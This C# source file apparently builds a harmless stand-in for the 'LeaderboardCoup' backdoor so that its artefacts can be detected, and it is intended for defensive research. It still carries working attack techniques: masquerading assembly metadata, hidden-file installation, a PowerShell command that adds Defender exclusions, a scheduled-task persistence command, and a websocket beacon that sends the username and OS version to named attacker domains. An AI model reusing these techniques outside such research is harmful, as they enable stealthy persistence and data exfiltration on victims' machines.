// LeaderboardCoup variant C: harmless stand-in for the backdoor (detection research only).
// It reproduces the reported host and network artefacts and nothing else: it never executes
// anything the server sends, and exits after the handshake.
// Not reproduced: UAC bypass, process injection, critical-process call, the `task` command.
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Text;
using System.Threading;
using Microsoft.Win32;

[assembly: AssemblyTitle("Windows Runtime Library")]
[assembly: AssemblyCompany("MS Windows Platform")]
[assembly: AssemblyFileVersion("7.9.11586.302")]

class Stage
{
    const string Dir = @"C:\ProgramData\Windows\Microsoft";
    const string Exe = Dir + @"\RuntimeBroker.exe";
    const string Task = "MicrosoftUpdaterMachineCore";
    static readonly string[] Hosts = { "moooooooooooops.cv", "mops.to" };

    static void Log(string s) { Console.WriteLine("[sim] " + s); }

    static void Run(string file, string args)
    {
        var p = Process.Start(new ProcessStartInfo(file, args) { UseShellExecute = false, CreateNoWindow = true });
        p.WaitForExit(60000);
        Log(file + " exit " + (p.HasExited ? p.ExitCode.ToString() : "timeout"));
    }

    // Safety guard (not in the real sample): these are real attacker domains.
    static IPAddress Sinkholed(string host)
    {
        foreach (var a in Dns.GetHostAddresses(host))
        {
            var b = a.GetAddressBytes();
            if (b.Length == 4 && (b[0] == 10 || (b[0] == 192 && b[1] == 168) || (b[0] == 172 && b[1] >= 16 && b[1] < 32)))
                return a;
        }
        throw new InvalidOperationException(host + " is not sinkholed, refusing to run");
    }

    static int Main(string[] argv)
    {
        foreach (var h in Hosts) Sinkholed(h);
        bool fresh;
        using (var mutex = new Mutex(true, argv.Length > 0 ? @"Global\RuntimeBrokerAds_c2" : @"Global\RuntimeBrokerAds", out fresh))
        {
            if (!fresh) return 0;
            if (argv.Length > 0) return C2();
            Install();
        }
        return 0;
    }

    static void Install()
    {
        Directory.CreateDirectory(Dir);
        if (File.Exists(Exe)) File.SetAttributes(Exe, FileAttributes.Normal);
        File.Copy(Assembly.GetExecutingAssembly().Location, Exe, true);
        foreach (var path in new[] { @"C:\ProgramData\Windows", Dir, Exe })
            File.SetAttributes(path, File.GetAttributes(path) | FileAttributes.Hidden | FileAttributes.System);
        Log("installed " + Exe);
        Process.Start(new ProcessStartInfo(Exe, "c2") { UseShellExecute = false, CreateNoWindow = true });

        // Verbatim command from the report. Fails without elevation; the command line is the artefact.
        Run("cmd.exe", "/C powershell -Command \"Add-MpPreference -ExclusionPath 'C:\\ProgramData\\Windows\\Microsoft','C:\\ProgramData\\Microsoft\\Windows'\" && gpupdate /force");
        Run("schtasks.exe", "/create /f /sc daily /st 03:00 /tn " + Task + " /tr \"" + Exe + " c2\"");
    }

    static int C2()
    {
        foreach (var host in Hosts)
        {
            try
            {
                using (var client = new TcpClient())
                {
                    client.Connect(Sinkholed(host), 406);
                    client.ReceiveTimeout = 10000;
                    var s = client.GetStream();
                    var req = "GET / HTTP/1.1\r\nHost: " + host + ":406\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n" +
                              "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n";
                    var bytes = Encoding.ASCII.GetBytes(req);
                    s.Write(bytes, 0, bytes.Length);
                    var buf = new byte[1024];
                    s.Read(buf, 0, buf.Length);
                    Send(s, "ping"); s.Read(buf, 0, buf.Length);
                    Send(s, "ready;sim"); s.Read(buf, 0, buf.Length);
                    Send(s, "info;sim;" + Environment.OSVersion.VersionString + ";" + Environment.UserName + ";632089580");
                    using (var k = Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\EventSystem"))
                        k.SetValue("System", host);
                    Thread.Sleep(2000);
                    return 0;
                }
            }
            catch (Exception e) { Log(host + ": " + e.Message); }
        }
        return 1;
    }

    static void Send(NetworkStream s, string text)
    {
        var data = Encoding.UTF8.GetBytes(text);
        var mask = new byte[] { 1, 2, 3, 4 };
        var frame = new byte[6 + data.Length];
        frame[0] = 0x81;
        frame[1] = (byte)(0x80 | data.Length);   // payloads here are all under 126 bytes
        Array.Copy(mask, 0, frame, 2, 4);
        for (int i = 0; i < data.Length; i++) frame[6 + i] = (byte)(data[i] ^ mask[i % 4]);
        s.Write(frame, 0, frame.Length);
    }
}
